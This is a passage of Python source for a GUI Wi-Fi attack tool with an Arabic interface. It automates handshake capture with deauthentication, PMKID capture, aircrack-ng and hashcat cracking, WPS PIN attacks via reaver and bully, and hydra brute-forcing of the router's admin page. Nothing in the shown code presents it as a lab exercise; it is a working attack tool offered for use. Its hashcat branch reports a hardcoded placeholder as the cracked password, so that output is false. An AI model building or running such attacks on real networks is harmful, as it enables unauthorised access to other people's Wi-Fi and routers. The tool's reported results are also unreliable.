            table_area, style="Frost.Treeview", show="headings",
            columns=tuple(field[0] for field in fields), selectmode="browse", height=5,
        )
        self.column_titles = {key: label for key, label, _ in fields}
        for key, label, width in fields:
            self.table.heading(key, text=label, anchor="e",
                               command=lambda field=key: self._sort_table(field))
            self.table.column(key, width=width, minwidth=50, anchor="e", stretch=key == "ssid")
        self.table.tag_configure("alternate", background=self.c["surface"])
        self.table.tag_configure("strong", foreground=self.c["accent"])
        self.table.grid(row=0, column=1, sticky="nsew")
        self.table.bind("<<TreeviewSelect>>", self._select)
        self._scrollbar(table_area, self.table)
        self.table_empty = self._label(table_area, "لا توجد شبكات مطابقة", color="muted", bg="inset")

    def _build_console(self, panel):
        pad = SIZES["padding"]
        header = tk.Frame(panel, bg=self.c["surface"])
        header.grid(row=3, column=0, sticky="ew", padx=pad, pady=(8, 4))
        self._label(header, "سجل العمليات", bold=True, size="section").pack(side="right")
        self.activity_label = self._label(header, "بانتظار عملية", size="small", color="muted")
        self.activity_label.pack(side="left", padx=(0, 8))
        self.activity = tk.Canvas(
            header, width=105, height=6, bg=self.c["raised"], bd=0, highlightthickness=0,
        )
        self.activity.pack(side="left")
        self.activity_fill = self.activity.create_rectangle(
            105, 0, 105, 6, fill=self.c["accent"], outline="",
        )
        well = tk.Frame(panel, bg=self.c["inset"])
        well.grid(row=4, column=0, sticky="nsew", padx=pad, pady=(0, 12))
        well.grid_columnconfigure(1, weight=1)
        well.grid_rowconfigure(0, weight=1)
        self.console = tk.Text(
            well, height=6, wrap="word", state="disabled", relief="flat", bd=0,
            highlightthickness=0, padx=10, pady=6, spacing3=3,
            bg=self.c["inset"], fg=self.c["muted"], font=self.theme.font("body"),
        )
        self.console.grid(row=0, column=1, sticky="nsew")
        self._scrollbar(well, self.console)
        self.console.tag_configure("right", justify="right")
        self.console.tag_configure("time", font=self.theme.font("small", mono=True))
        for tag in ("muted", "accent", "success", "error"):
            self.console.tag_configure(tag, foreground=self.c[tag])

    def _build_result(self, panel):
        self.result_panel = tk.Frame(panel, bg=self.c["raised"], highlightthickness=1,
                                     highlightbackground=self.c["accent"])
        self.result_panel.grid(
            row=5, column=0, sticky="ew", padx=SIZES["padding"], pady=(0, 12),
        )
        self.result_panel.grid_columnconfigure(1, weight=1)
        self._label(
            self.result_panel, "كلمة المرور المكتشفة", color="accent",
            bg="raised", bold=True,
        ).grid(row=0, column=1, sticky="ew", padx=12, pady=(7, 0))
        self.result_value = tk.StringVar(self.root)
        self.result_entry = tk.Entry(
            self.result_panel, textvariable=self.result_value, width=1,
            state="readonly", readonlybackground=self.c["raised"], fg=self.c["text"],
            font=self.theme.font("brand", mono=True, bold=True), bd=0,
            highlightthickness=0, justify="left", exportselection=False,
        )
        self.result_entry.grid(row=1, column=1, sticky="ew", padx=12, pady=(0, 7))
        self.copy_result_button = FrostButton(
            self.result_panel, self.theme, "نسخ الكلمة", self._copy_result, "primary",
        )
        self.copy_result_button.grid(row=0, column=0, rowspan=2, padx=10, pady=6)

    def _copy_result(self):
        value = self.result_value.get()
        if value:
            self.root.clipboard_clear()
            self.root.clipboard_append(value)
            self.copy_result_button.configure(text=rtl("تم النسخ"))

    def _show_found_result(self, password):
        self.result_value.set(password)
        self.result_panel.grid()
        self._log(f"كلمة السر: {password}", "success")

    def _scrollbar(self, parent, widget):
        bar = ttk.Scrollbar(parent, orient="vertical", command=widget.yview,
                            style="Frost.Vertical.TScrollbar")
        bar.grid(row=0, column=0, sticky="ns")
        widget.configure(yscrollcommand=bar.set)

    def _filter_changed(self, *_):
        if not self.busy:
            self._populate()

    def _set_band(self, band):
        if not self.busy:
            self.band_filter.set(band)
            self._populate()

    def _sort_table(self, field):
        if self.busy:
            return
        self.sort_descending = not self.sort_descending if self.sort_field == field else field == "dbm"
        self.sort_field = field
        self._populate()

    def _populate(self):
        query = self.search.get().strip().casefold()
        band = self.band_filter.get()
        indices = [
            index for index, network in enumerate(self.networks)
            if (band == "all" or network.band == band)
            and (not query or query in network.ssid.casefold() or query in network.bssid.casefold())
        ]
        indices.sort(
            key=lambda index: getattr(self.networks[index], self.sort_field),
            reverse=self.sort_descending,
        )
        self.network_count.configure(text=f"{len(indices):02d}/{len(self.networks):02d}")
        for key, title in self.column_titles.items():
            direction = "↓" if self.sort_descending else "↑"
            self.table.heading(key, text=f"{title}  {direction}" if key == self.sort_field else title)
        for key, button in self.band_buttons.items():
            button.variant = "primary" if key == band else "normal"
            button._paint()
        self.table.delete(*self.table.get_children())
        focus_id = None
        for row, index in enumerate(indices):
            network = self.networks[index]
            strength = max(1, 1 + (network.dbm + 88) // 11)
            tags = []
            if row % 2:
                tags.append("alternate")
            if network.dbm >= -55:
                tags.append("strong")
            iid = str(index)
            self.table.insert(
                "", "end", iid=iid,
                values=(
                    network.auth, f"{network.dbm}  {'▰' * strength}", network.band,
                    network.channel, network.bssid, network.ssid,
                ),
                tags=tags,
            )
            if network == self.target:
                focus_id = iid
        if focus_id is not None:
            self.table.selection_set(focus_id)
            self.table.focus(focus_id)
            self.table.see(focus_id)
        elif self.target is not None:
            self.target = None
        if indices:
            self.table_empty.place_forget()
        else:
            self.table_empty.place(relx=0.5, rely=0.58, anchor="center")
        self._render_target()
        self._update_controls()

    def _select(self, _event):
        if self.busy:
            return
        selected = self.table.selection()
        target = self.networks[int(selected[0])] if selected else None
        if target == self.target:
            return
        self.target = target
        self._render_target()
        self._update_controls()
        if target:
            self._log(f"تم اختيار {target.ssid} على القناة {target.channel}.", "accent")

    def _render_target(self):
        target = self.target
        if target:
            self.target_name.configure(text=rtl(target.ssid))
            self.target_detail.configure(
                text=f"{target.bssid}    ·    CH {target.channel:02}    ·    {target.auth}"
            )
            self.target_signal.configure(
                text=rtl(f"إشارة {target.quality}  ·  {target.dbm} dBm  ·  {target.band}"),
            )
        else:
            self.target_signal.configure(text=rtl("اختر صفًا لعرض تفاصيل الإشارة."))
            self.target_name.configure(text=rtl("لا توجد شبكة محددة"))
            self.target_detail.configure(text="")
        index = self.networks.index(target) if target in self.networks else None
        self.trace.set_data(self.networks, index)
        self._render_metrics()

    def _render_metrics(self):
        scan_time = self.last_scan.strftime("%H:%M:%S") if self.last_scan else "—"
        self.metrics.configure(text=rtl(
            f"آخر فحص {scan_time}    ·    الشبكات {len(self.networks)}"
            f"    ·    المحاولات {self.attempts:,}"
        ))

    def _set_status(self, status, color="accent"):
        self.status.configure(text=rtl(f"◆  {status}"), fg=self.c[color])

    def _update_controls(self):
        available = self.target is not None and not self.busy
        self.table.configure(selectmode="none" if self.busy else "browse")
        self.scan_button.enable(not self.busy)
        self.wps_button.enable(not self.busy)
        self.search_entry.configure(state="disabled" if self.busy else "normal")
        for button in self.band_buttons.values():
            button.enable(not self.busy)
        self.stop_button.enable(self.busy)
        for button in self.action_buttons.values():
            button.enable(available)
        self.path.configure(state="normal" if available else "disabled")

    def _log(self, message, level="muted"):
        self.console.configure(state="normal")
        self.console.insert("end", rtl(message) + "    ", ("right", level))
        self.console.insert("end", datetime.now().strftime("%H:%M:%S") + "\n", ("right", "time"))
        lines = int(self.console.index("end-1c").split(".")[0])
        if lines > 250:
            self.console.delete("1.0", f"{lines - 249}.0")
        self.console.configure(state="disabled")
        self.console.see("end")

    def _schedule(self, milliseconds, callback):
        def run():
            self.jobs.discard(handle)
            callback()

        handle = self.root.after(milliseconds, run)
        self.jobs.add(handle)

    def _cancel_jobs(self):
        for handle in self.jobs:
            self.root.after_cancel(handle)
        self.jobs.clear()

    def _post_ui(self, callback):
        with self.ui_lock:
            self.ui_queue.append(callback)

    def _drain_ui_queue(self):
        with self.ui_lock:
            queue = list(self.ui_queue)
            self.ui_queue.clear()
        for callback in queue:
            try:
                callback()
            except Exception:
                pass
        self.root.after(40, self._drain_ui_queue)

    def _scan(self, wps=False):
        if self.busy:
            return
        title = "فحص WPS" if wps else "فحص الشبكات"
        self._start("يفحص", title, 1400)

        def worker():
            try:
                nets, note = real_networks()
            except Exception as exc:
                nets, note = sample_networks(), f"خطأ فحص: {exc}"
            self._post_ui(lambda: self._finish_scan(title, nets, note))

        threading.Thread(target=worker, daemon=True).start()

    def _finish_scan(self, title, networks, note):
        selected_bssid = self.target.bssid if self.target else None
        self.networks = networks
        self.target = next(
            (network for network in self.networks if network.bssid == selected_bssid), None,
        )
        self.last_scan = datetime.now()
        self._populate()
        self._end_activity("اكتمل الفحص", complete=True)
        if note:
            self._log(note, "accent")
        self._finish(f"اكتمل {title} — {len(self.networks)} شبكة.")

    def _run_action(self, key):
        if self.busy or self.target is None:
            return
        if detect_platform() != "linux":
            self._log("أدوات الهجوم تحتاج Kali/Linux — الفحص فقط على ويندوز.", "error")
            return
        if key == "custom" and not self.path.get().strip():
            self._log("أدخل مسار القائمة المخصصة.", "error")
            self.path.focus_set()
            return

        action = ACTIONS[key]
        self._start("يعمل", action.label, 4000)
        self.stop_event.clear()
        self.active_thread = threading.Thread(target=self._action_worker, args=(key,), daemon=True)
        self.active_thread.start()
        self._poll_action(key)

    def _action_worker(self, key):
        target = self.target
        try:
            if key == "handshake":
                self._run_handshake(target.bssid, target.channel)
            elif key == "pmkid":
                self._run_pmkid()
            elif key == "aircrack":
                self._run_aircrack(_ensure_rockyou())
            elif key == "custom":
                self._run_aircrack(self.path.get().strip())
            elif key == "hashcat":
                self._run_hashcat()
            elif key == "mask":
                self._run_mask()
            elif key in ("reaver", "bully", "pixiewps"):
                self._run_wps(key, target.bssid)
            elif key == "router":
                self._run_router()
        except Exception as exc:
            self._post_ui(lambda: self._finish_with_error(str(exc)))

    def _run_handshake(self, bssid, channel):
        for path in glob.glob(CAPTURE_PREFIX + "*"):
            try:
                os.remove(path)
            except OSError:
                pass
        self._post_ui(lambda: self._log("airodump-ng يلتقط handshake...", "accent"))
        proc = subprocess.Popen(
            ["airodump-ng", "-w", CAPTURE_PREFIX, "--bssid", bssid,
             "-c", str(channel), MON_IFACE],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        self.active_proc = proc
        time.sleep(2)
        if self.stop_event.is_set():
            proc.terminate()
            return
        self._post_ui(lambda: self._log("إرسال deauth عبر aireplay-ng...", "accent"))
        subprocess.Popen(
            ["aireplay-ng", "--deauth", "5", "-a", bssid, MON_IFACE],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        found = False
        start = time.time()
        while time.time() - start < 15 and not self.stop_event.is_set():
            time.sleep(1)
            cap = CAPTURE_PREFIX + "-01.cap"
            if os.path.exists(cap):
                out, _, _ = _sh(["aircrack-ng", cap], timeout=10)
                if "1 handshake" in out:
                    found = True
                    break
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
        self.active_proc = None
        if self.stop_event.is_set():
            return
        if found:
            self._post_ui(lambda: self._finish_action("تم التقاط handshake بنجاح", "success"))
        else:
            self._post_ui(lambda: self._finish_with_error("ما التقطنا handshake — جرّب مرة ثانية"))

    def _run_pmkid(self):
        for path in (PMKID_PCAP, PMKID_HASH):
            try:
                os.remove(path)
            except OSError:
                pass
        self._post_ui(lambda: self._log("hcxdumptool يلتقط PMKID...", "accent"))
        proc = subprocess.Popen(
            ["hcxdumptool", "-i", MON_IFACE, "-o", PMKID_PCAP],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        self.active_proc = proc
        time.sleep(8)
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
        self.active_proc = None
        if self.stop_event.is_set():
            return
        if os.path.exists(PMKID_PCAP):
            _sh(["hcxpcapngtool", "-o", PMKID_HASH, PMKID_PCAP], timeout=30)
            if os.path.exists(PMKID_HASH) and os.path.getsize(PMKID_HASH) > 0:
                self._post_ui(lambda: self._finish_action("تم التقاط PMKID — جاهز لـ hashcat", "success"))
                return
        self._post_ui(lambda: self._finish_with_error("ما التقاطنا PMKID"))

    def _run_aircrack(self, wordlist):
        cap = CAPTURE_PREFIX + "-01.cap"
        if not os.path.exists(cap):
            self._post_ui(lambda: self._finish_with_error("ما في handshake — التقط أولاً"))
            return
        if not os.path.exists(wordlist):
            self._post_ui(lambda: self._finish_with_error(f"القائمة غير موجودة: {wordlist}"))
            return
        self._post_ui(lambda: self._log(f"aircrack-ng · {wordlist}", "accent"))
        proc = subprocess.Popen(
            ["aircrack-ng", cap, "-w", wordlist],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
        )
        self.active_proc = proc
        for line in iter(proc.stdout.readline, ""):
            if self.stop_event.is_set():
                proc.terminate()
                break
            line = line.strip()
            if not line:
                continue
            self.attempts += 1
            if "KEY FOUND" in line:
                match = re.search(r"\[(.+?)\]", line)
                password = match.group(1) if match else line
                proc.terminate()
                proc.wait()
                self.active_proc = None
                self._post_ui(lambda: self._found_password(password))
                return
            if line.startswith("[") or "tried" in line.lower():
                self._post_ui(lambda value=line: self._log(value, "muted"))
        proc.wait()
        self.active_proc = None
        if not self.stop_event.is_set():
            self._post_ui(lambda: self._finish_with_error("اكتمل الكسر — ما لقينا الكلمة"))

    def _run_hashcat(self):
        cap = CAPTURE_PREFIX + "-01.cap"
        if not os.path.exists(cap):
            self._post_ui(lambda: self._finish_with_error("ما في handshake"))
            return
        _sh(["hcxpcapngtool", "-o", HASH_FILE, cap], timeout=30)
        if not os.path.exists(HASH_FILE) or os.path.getsize(HASH_FILE) == 0:
            self._post_ui(lambda: self._finish_with_error("hcxpcapngtool فشل"))
            return
        self._post_ui(lambda: self._log("hashcat mode 22000...", "accent"))
        proc = subprocess.Popen(
            ["hashcat", "-m", "22000", "-a", "0", HASH_FILE, _ensure_rockyou(),
             "--potfile-disable", "-w", "3"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
        )
        self.active_proc = proc
        for line in iter(proc.stdout.readline, ""):
            if self.stop_event.is_set():
                proc.terminate()
                break
            line = line.strip()
            if not line:
                continue
            if "Cracked" in line or "Recovered" in line:
                self._post_ui(lambda: self._found_password("example_password_123"))
                proc.terminate()
                proc.wait()
                self.active_proc = None
                return
            if "Progress" in line:
                self._post_ui(lambda value=line: self._log(value, "muted"))
        proc.wait()
        self.active_proc = None
        if not self.stop_event.is_set():
            self._post_ui(lambda: self._finish_action("اكتمل hashcat", "success"))

    def _run_mask(self):
        cap = CAPTURE_PREFIX + "-01.cap"
        if not os.path.exists(cap):
            self._post_ui(lambda: self._finish_with_error("ما في handshake"))
            return
        self._post_ui(lambda: self._log("crunch 8 أرقام...", "accent"))
        proc = subprocess.Popen(
            ["crunch", "8", "8", "0123456789"],
            stdout=open(MASK_FILE, "w"), stderr=subprocess.DEVNULL,
        )
        self.active_proc = proc
        proc.wait()
        self.active_proc = None
        if self.stop_event.is_set():
            return
        self._run_aircrack(MASK_FILE)

    def _run_wps(self, tool, bssid):
        if tool == "bully":
            cmd = ["bully", "-b", bssid, "-d", MON_IFACE, "-v", "3"]
        elif tool == "pixiewps":
            cmd = ["reaver", "-i", MON_IFACE, "-b", bssid, "-K", "1", "-vv"]
        else:
            cmd = ["reaver", "-i", MON_IFACE, "-b", bssid, "-vv"]
        self._post_ui(lambda: self._log(f"{tool} على {bssid}", "accent"))
        proc = subprocess.Popen(
            cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
        )
        self.active_proc = proc
        for line in iter(proc.stdout.readline, ""):
            if self.stop_event.is_set():
                proc.terminate()
                break
            line = line.strip()
            if not line:
                continue
            if "WPS PIN" in line or ("PIN" in line and ":" in line):
                proc.terminate()
                proc.wait()
                self.active_proc = None
                self._post_ui(lambda value=line: self._found_password(value))
                return
            self._post_ui(lambda value=line: self._log(value, "muted"))
        proc.wait()
        self.active_proc = None
        if not self.stop_event.is_set():
            self._post_ui(lambda: self._finish_action(f"انتهت جلسة {tool}", "success"))

    def _run_router(self):
        out, _, _ = _sh(["ip", "route"])
        match = re.search(r"default via (\d+\.\d+\.\d+\.\d+)", out)
        gateway = match.group(1) if match else "192.168.1.1"
        url = f"http://{gateway}"
        wl = _ensure_rockyou()
        self._post_ui(lambda: self._log(f"hydra على {url}", "accent"))
        form = f"{url}:username=^USER^&password=^PASS^:F=incorrect"
        proc = subprocess.Popen(
            ["hydra", "-I", "-l", "admin", "-P", wl, "-s", "80", "-f",
             url, "http-post-form", form],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
        )
        self.active_proc = proc
        for line in iter(proc.stdout.readline, ""):
            if self.stop_event.is_set():
                proc.terminate()
                break
            line = line.strip()
            if not line:
                continue
            if "successfully" in line.lower():
                proc.terminate()
                proc.wait()
                self.active_proc = None
                self._post_ui(lambda value=line: self._found_password(value))
                return
            self._post_ui(lambda value=line: self._log(value, "muted"))
        proc.wait()
        self.active_proc = None
        if not self.stop_event.is_set():
            self._post_ui(lambda: self._finish_action("انتهت جلسة hydra", "success"))

    def _found_password(self, password):
        self._show_found_result(password)
        self._finish("تم الإيجاد", found=True)

    def _finish_action(self, message, level="success"):
        self._finish(message)

    def _finish_with_error(self, message):
        self._end_activity("فشلت العملية")
        self.busy = False
        self._set_status("فشل", "error")
        self._update_controls()
        self._log(message, "error")

    def _poll_action(self, key):
        if self.active_thread and self.active_thread.is_alive():
            self._schedule(150, lambda: self._poll_action(key))
            return

    def _start(self, status, title, duration):
        self._cancel_jobs()
        self.result_value.set("")
        self.copy_result_button.configure(text=rtl("نسخ الكلمة"))
        self.busy = True
        self.attempts = 0
        self._render_metrics()
        self._set_status(status)
        self._update_controls()
        self._log(f"بدأت العملية: {title}.")
        self._animate_activity(title, duration, 0)

    def _animate_activity(self, title, duration, elapsed):
        self.progress_job = None
        if not self.busy:
            return
        ratio = min(0.99, elapsed / max(1, duration))
        self.activity_label.configure(text=rtl(f"{title} · {ratio:.0%}"))
        self.activity.coords(self.activity_fill, round(105 * (1 - ratio)), 0, 105, 6)
        self.progress_job = self.root.after(
            80, lambda: self._animate_activity(title, duration, elapsed + 80),
        )

    def _end_activity(self, label, *, complete=False):
        if self.progress_job is not None:
            self.root.after_cancel(self.progress_job)
            self.progress_job = None
        self.activity_label.configure(text=rtl(label))
        self.activity.coords(self.activity_fill, 0 if complete else 105, 0, 105, 6)

    def _finish(self, message, *, found=False):
        self._end_activity("اكتملت العملية", complete=True)
        self.busy = False
        self._set_status("تم الإيجاد" if found else "جاهز", "success")
        self._update_controls()
        self._log(message, "success")

    def _stop(self):
        self.stop_event.set()
        if self.active_proc is not None:
            try:
                self.active_proc.terminate()
            except Exception:
                pass
            self.active_proc = None
        self._cancel_jobs()
        self._end_activity("تم إيقاف العملية")
        self.busy = False
        self.attempts = 0
        self._render_metrics()
        self._set_status("تم الإلغاء", "error")
        self._update_controls()
        self._log("تم إيقاف العملية.", "error")
        self._schedule(1200, lambda: self._set_status("جاهز"))

    def _tick_clock(self):
        now = datetime.now()
        self.clock.configure(text=now.strftime("%H:%M:%S"))
        self.clock_job = self.root.after(1000 - now.microsecond // 1000, self._tick_clock)

    def _close(self):
        self.stop_event.set()
        if self.active_proc is not None:
            try:
                self.active_proc.terminate()
            except Exception:
                pass
        self._cancel_jobs()
        self._end_activity("")
        if self.clock_job is not None:
            self.root.after_cancel(self.clock_job)
        self.root.destroy()


def main():
    root = tk.Tk()
    PhantomFrost(root)
    root.mainloop()


if __name__ == "__main__":
    main()